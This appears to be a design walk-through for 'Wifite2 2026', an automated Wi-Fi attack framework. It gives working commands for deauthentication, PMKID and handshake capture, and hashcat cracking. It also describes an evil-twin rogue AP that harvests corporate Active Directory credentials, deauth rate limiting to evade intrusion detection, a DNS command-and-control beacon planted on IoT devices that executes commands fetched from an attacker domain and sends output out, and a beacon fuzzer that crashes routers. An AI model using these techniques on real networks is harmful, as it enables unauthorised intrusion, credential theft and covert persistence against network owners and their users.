# Wifite2 2026 — How It Works

> A complete technical walk-through of every major system, from the moment you press Enter to the moment a password appears on screen.

---

## Table of Contents

1. [The Big Picture](#1-the-big-picture)
2. [Scan Phase](#2-scan-phase)
3. [Target Selection & AI Strategy](#3-target-selection--ai-strategy)
4. [Attack Execution Pipeline](#4-attack-execution-pipeline)
5. [Password Cracking Engine](#5-password-cracking-engine)
6. [Stealth & WIDS Evasion](#6-stealth--wids-evasion)
7. [OSINT Wordlist Generation](#7-osint-wordlist-generation)
8. [Cloud GPU Cracking](#8-cloud-gpu-cracking)
9. [WPA-Enterprise / 802.1X Path](#9-wpa-enterprise--8021x-path)
10. [DNS C2 Persistence](#10-dns-c2-persistence)
11. [Web Dashboard Real-Time Sync](#11-web-dashboard-real-time-sync)
12. [GPS Wardriving Pipeline](#12-gps-wardriving-pipeline)
13. [Multi-Adapter Swarm](#13-multi-adapter-swarm)
14. [Firmware Fuzzer](#14-firmware-fuzzer)

---

## 1. The Big Picture

Wifite2 2026 is a **fully automated Wi-Fi security auditing framework**. It orchestrates a fleet of tools — `airodump-ng`, `aireplay-ng`, `hcxdumptool`, `hashcat`, `hostapd-wpe`, and optionally remote GPU APIs — into a single unified pipeline.

```
┌─────────────────────────────────────────────────────────────────┐
│                   WIFITE2 2026 ENGINE                           │
│                                                                 │
│  ┌──────────┐    ┌────────────┐    ┌──────────┐    ┌────────┐  │
│  │  SCAN    │───▶│ AI DECIDE  │───▶│  ATTACK  │───▶│ CRACK  │  │
│  │ airodump │    │ ml_strategy│    │ pmkid/hs │    │hashcat │  │
│  └──────────┘    └────────────┘    └──────────┘    └────────┘  │
│        │                │                │               │      │
│        ▼                ▼                ▼               ▼      │
│  ┌──────────┐    ┌────────────┐    ┌──────────┐    ┌────────┐  │
│  │  GPS     │    │  SWARM     │    │ STEALTH  │    │  WEB   │  │
│  │ wardriver│    │ multi-card │    │  deauth  │    │  dash  │  │
│  └──────────┘    └────────────┘    └──────────┘    └────────┘  │
└─────────────────────────────────────────────────────────────────┘
```

Every phase communicates through a shared **DashboardState** store (thread-safe dict). Updates stream in real time to the web browser via WebSocket, and optionally to GPS database and webhook endpoints.

---

## 2. Scan Phase

**File:** `wifite/tools/airodump.py`  
**What runs:** `airodump-ng --output-format csv --write-interval 1 <interface>`

### How scanning works

1. Your wireless adapter is set to **monitor mode** (`iw dev wlan1 set type monitor`)
2. The adapter continuously listens on all channels (or a fixed channel in Swarm Mode)
3. `airodump-ng` writes a CSV file every 1 second
4. Wifite's `Airodump` class tails the CSV, parses new rows, and updates the target list
5. Each row becomes a `Target` object with: `bssid`, `essid`, `encryption`, `channel`, `power`, `clients[]`

```
CSV row example:
AA:BB:CC:DD:EE:FF, -65, 6, WPA2 CCMP CCMP, MyNetwork, 3
     BSSID         Sig  Ch   Encryption         ESSID  Clients
```

### Client association

Clients appear in the second section of the airodump CSV:
```
AA:BB:CC:DD:EE:FF, 11:22:33:44:55:66, -72, 100, 0, ...
     AP BSSID          Client MAC      Sig  ...
```

These are attached to their parent Target as `target.clients = [Client(...), ...]`. Having clients is critical for handshake attacks.

---

## 3. Target Selection & AI Strategy

**File:** `wifite/util/ml_strategy.py`

When a target is selected (auto or manual), the **AttackBrain** class scores every possible attack type:

### Feature extraction
```python
features = {
    'enc_type':    'wpa2',         # from encryption field
    'has_wps':     True,           # WPS beacon tag detected
    'wps_version': '2.0',
    'num_clients': 3,              # from client list
    'signal':      -60,            # dBm power reading
    'oui_prefix':  '00:1D:0F',    # first 3 octets of BSSID
    'is_pixie_vuln': True,        # OUI in known-vuln list
    'essid_type':  'isp_default', # from ESSID regex
    'hour':        14,             # time of day
    'is_office_hours': True,
}
```

### Scoring model
Each attack gets a base score + bonuses:

| Attack | Base | Conditions for bonus |
|--------|------|----------------------|
| `wps_pixie` | 0.55 | +0.35 if OUI is known Pixie-dust vulnerable |
| `pmkid` | 0.70 | +0.15 if clients > 0, +0.10 if signal > -65dBm |
| `handshake` | 0.55 | +0.08 per client, +0.10 if office hours |
| `enterprise` | 0.35 | +0.30 if business ESSID keyword detected |
| `wep` | 0.98 | Always — WEP is completely broken |

Scores are then **blended with historical win rates** from SQLite (70% model + 30% history) and the highest scorer wins.

---

## 4. Attack Execution Pipeline

After AI strategy selection, the specific attack module runs:

### WPS Pixie Dust
```
wifite → Reaver/Bully --pixie-dust → extract PSK if vulnerable
```
Pixie Dust works by exploiting a weak random number generator in WPS. The AP reveals its private key through two DH nonces during the WPS handshake. Takes 0–30 seconds on vulnerable routers.

### PMKID (clientless)
```
hcxdumptool --enable_status=1 -o capture.pcapng <interface>
hcxpcapngtool -o hashes.hc22000 capture.pcapng
hashcat -m 22000 hashes.hc22000 wordlist.txt
```
PMKID is derived from: `PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP_MAC || STA_MAC)`.  
Because it's sent in the first EAPOL frame without any client present, you can capture it without deauthenticating anyone.

### WPA Handshake
```
aireplay-ng -0 2 -a <BSSID> -c <CLIENT> <interface>
airodump-ng --bssid <BSSID> --channel X -w capture <interface>
aircrack-ng -w wordlist.txt capture-01.cap
```
Deauthentication forces the client to reconnect, during which the 4-way handshake is broadcast. Captured as a raw `.cap` file, then dictionary-attacked.

---

## 5. Password Cracking Engine

**Files:** `wifite/tools/hashcat.py`, `wifite/util/smart_crack.py`

### 4-stage pipeline (fastest to slowest)

```
Stage A: Vendor OUI defaults     (ms)  — 14 known default passwords by router brand
Stage B: ESSID micro-wordlist    (ms)  — essid+year, essid+suffix, case variants
Stage C: OSINT deep wordlist     (s)   — 400+ mutations from ESSID, OUI brand, leet
Stage D: Cloud GPU crack         (s)   — offload to remote rig if configured
           │
           ▼ (if all above fail)
Stage 1: Full wordlist + GPU     (min) — main wordlist with hashcat -w 4 (GPU workload 4)
Stage 2: Rule-based mutations    (min) — best64.rule → rockyou-30000 → dive.rule
Stage 3: 16 mask patterns        (hrs) — ?d×8..12, ?a×8..10, etc.
```

### Hashcat modes
| Hash type | Mode | Format |
|-----------|------|--------|
| PMKID | 22000 | `PMKID*BSSID*STMAC*ESSID` |
| WPA Handshake | 22000 | Combined hc22000 format |
| MSCHAPv2 (NTLMv2) | 5600 | `user::domain:chall:resp:resp` |
| WEP | 7100 | Direct aircrack |

---

## 6. Stealth & WIDS Evasion

**File:** `wifite/util/stealth_deauth.py`

Wireless Intrusion Detection Systems (WIDS) watch for:
- Bursts of deauth frames (>10/second is immediately flagged)
- Deauths to non-associated clients
- Channel-mismatch deauths

### Protection Management Frames (PMF / 802.11w)
```python
# If AP has PMF required:
if pmf_status == 'required':
    strategy = 'passive'  # Cannot send management frames → skip deauth
```
PMF cryptographically signs management frames. Sending unsigned deauths is silently dropped by the AP hardware.

### Rate limiting
```
MAX_DEAUTHS_PER_TARGET = 50   # Hard session cap
RATE_WINDOW_SECONDS = 10       # Rolling window
RATE_MAX_PER_WINDOW = 20       # Max in any 10s window
PACKET_JITTER_RANGE = (0.5, 1.5)  # Random delay seconds
```

### Priority chain
```
1. PMKID (zero deauths — completely passive)
2. Passive sniff waiting for natural reconnect
3. Stealth targeted (2–3 deauths to specific client only)
4. Broadcast deauth (last resort, most detectable)
```

---

## 7. OSINT Wordlist Generation

**File:** `wifite/util/osint_wordlist.py`

For target `StarBucks_Guest` with BSSID `00:17:3F:AA:BB:CC`:

```
Step 1: ESSID tokenization
  "StarBucks_Guest" → ["star", "bucks", "guest", "starbucks"]

Step 2: OUI brand injection
  "00:17:3F" → Belkin → adds "belkin", "Belkin", "BELKIN"

Step 3: Year/season patterns
  "starbucks2024", "starbucks2025", "StarBucks@2024", ...

Step 4: Business keyword detection
  "guest" → business mode → adds "guest123", "GuestWifi", ...

Step 5: Leet speak mutations
  "starbucks" → "st@rbuck$", "5tarbucks", "st4rbuck5", ...

Step 6: BSSID-derived (many routers use last 8 hex digits as PIN)
  "AABBCCDD" (last 8 of BSSID), "aabbccdd", int(0xAABBCCDD)
Result: 400–600 candidates
```

All done **locally** — no internet required.

---

## 8. Cloud GPU Cracking

**File:** `wifite/util/cloud_crack.py`

```
Local machine                     Remote GPU Rig
─────────────                     ──────────────
hashes.hc22000                    FastAPI server
      │                                 │
      └──► POST /crack ──────────────► Receive
           {hash_b64, essid}           │
                                       hashcat -m 22000
                                       │
           GET /status/job-id ◄────── Job running...
                │
           Response: {"status":"done","key":"hunter2"}
```

The protocol is completely hardware-agnostic. Any machine with hashcat + a GPU + internet can be a crack node. A minimal FastAPI server template is included in `cloud_crack.py` (commented section).

Polling interval: 10 seconds. Default timeout: 3600 seconds.

---

## 9. WPA-Enterprise / 802.1X Path

**File:** `wifite/attack/wpa_enterprise.py`

Corporate networks use **802.1X authentication** — a RADIUS server validates every client. No PSK exists on the AP. Standard attacks don't work.

### Attack chain
```
1. Spin up hostapd-wpe (rogue AP + built-in RADIUS server)
   → Same ESSID as target, same channel

2. Corporate laptop auto-probes for known network
   → Connects to rogue AP (strongest signal wins)

3. hostapd-wpe forces EAP downgrade sequence:
   AP:     "I support: PEAP, TTLS, TLS"
   Client: "Let's use PEAP"
   AP:     "OK, send MSCHAPv2 inside TLS"
   Client: → sends username + MSCHAPv2(challenge, NT-hash(password))

4. hostapd-wpe logs:
   username: CORP\alice
   challenge: aa:bb:cc:dd:ee:ff:00:11
   response: 11:22:33:...

5. Wifite converts to hashcat -m 5600 format → crack offline
   alice::CORP:aabbccddeeff0011:1122334455...

6. Recovered: CORP\alice : Passw0rd!
   → Active Directory credential, not just Wi-Fi
```

---

## 10. DNS C2 Persistence

**File:** `wifite/util/dns_tunnel.py`

After cracking a network, this module attempts to drop a beacon on an internal IoT device.

### Why DNS?
- UDP port 53 is allowed through **every** corporate firewall
- DNS traffic looks completely normal to defenders
- Survives Wi-Fi password changes (IoT devices stay connected)
- Traffic volume is tiny — hard to detect by volume analysis

### Data flow
```
IoT Device (beacon)              Your C2 Server
───────────────                  ──────────────
sleep 60                         Authoritative DNS for c2.yourdomain.com
nslookup abc123.hb.c2.you.com   ← heartbeat (A record query)
                                 records session alive

nslookup -type=TXT               ← polls for commands
  abc123.cmd.c2.you.com
                                ──► returns TXT = base64("id; whoami")

eval $(decode cmd)               executes: id; whoami
encode output as base64
split into 60-char chunks
for chunk in chunks:
  nslookup CHUNK.N.abc123.rsp.c2.you.com  ──► C2 receives + reassembles
```

---

## 11. Web Dashboard Real-Time Sync

**Files:** `wifite/ui/web_dashboard.py` (FastAPI), `wifite/ui/web/index.html`

```
Wifite Thread          DashboardState         Browser
────────────          ──────────────          ───────
scan()                   targets[]            WebSocket
  │                      attacks{}            connected
  ├─ new target ─────► update_targets() ─────► "targets" msg
  │                                           renderTargets()
  ├─ attack start ───► start_attack() ────────► "attack_started"
  │                                           showProgress()
  ├─ crack found ────► add_result() ──────────► "result"
  │                                           showCracked()
  └─ log line ───────► add_log() ─────────────► "log"
                                              appendLog()
```

All state is held in a Python `dict` protected by `threading.Lock()`. A background asyncio event loop handles WebSocket broadcast via `asyncio.run_coroutine_threadsafe()`. This lets synchronous Wifite threads safely push to async WebSocket clients.

---

## 12. GPS Wardriving Pipeline

**Files:** `wifite/util/wardriver.py`, `wifite/ui/web/warmap.html`

```
GPS Hardware                    Wardriver Module              SQLite DB
────────────                    ────────────────              ─────────
/dev/ttyUSB0 ──► NMEASource ──► GPSFix(lat,lon) ──► log_target() ──► networks table
    OR                                │                                    │
gpsd daemon ──► GpsdSource ──►        │              mark_cracked() ──►    │
                             background                                    │
                              thread                                       ▼
                                                            HTTP /api/networks
                                                                      │
                                                            warmap.html (browser)
                                                            Leaflet.js renders pins
```

The map auto-refreshes every 5 seconds. As you drive, new markers appear on the CartoDB dark map in real time.

---

## 13. Multi-Adapter Swarm

**File:** `wifite/util/swarm_manager.py`

### Without Swarm Mode (traditional)
```
wlan1: ch1 → ch2 → ch3 → ch4 → ch5 → ch6 → ... (hopping every ~100ms)
Result: each channel scanned once per ~1.5 seconds
        handshakes on non-primary channels get missed
```

### With Swarm Mode (5 adapters)
```
wlan1: ch  1  [locked] ──── captures 100% of ch1 traffic
wlan2: ch  6  [locked] ──── captures 100% of ch6 traffic
wlan3: ch 11  [locked] ──── captures 100% of ch11 traffic
wlan4: ch 36  [locked] ──── captures 100% of 5GHz traffic
wlan5: ch149  [locked] ──── captures 100% of high-5GHz traffic

Central merge: unified target list from all 5 CSV files
Result: ZERO missed handshakes. Total coverage, no latency.
```

---

## 14. Firmware Fuzzer

**File:** `wifite/util/frame_fuzzer.py`

Most routers run a tiny embedded Linux with a custom Wi-Fi driver (Broadcom wl.ko, Qualcomm ath10k, Realtek rtl8192). These drivers:
- Parse raw 802.11 management frames in kernel space
- Have minimal bounds checking (embedded = no memory safety)
- Often haven't been patched since 2018

### Attack: Malformed SSID beacon
```
Standard beacon: SSID tag = [ID=0][Len=14]["MY_NETWORK_SSID"]
                              max len = 32 bytes (IEEE standard)

Fuzzer sends: SSID tag = [ID=0][Len=255][<255 random bytes>]
```
If the driver doesn't validate the length field, it copies 255 bytes into a 32-byte stack buffer → **stack overflow → kernel panic → reboot**.

### Crash detection
The fuzzer simultaneously monitors the airwaves with a passive scanner. If the target BSSID disappears for 3+ consecutive 3-second scans, a crash is declared and handshake capture begins immediately (all IoT devices will reconnect).
